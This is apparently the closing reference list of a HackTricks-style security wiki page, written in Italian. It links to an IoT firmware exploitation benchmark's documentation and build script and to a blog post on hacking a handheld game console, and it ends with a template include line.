- [18] [Gemelli corretti di IoTPwnBench e guida alla creazione del firmware](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [Script di selezione della build di IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Modificare il My Arcade Contra Pocket Player - Parte II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
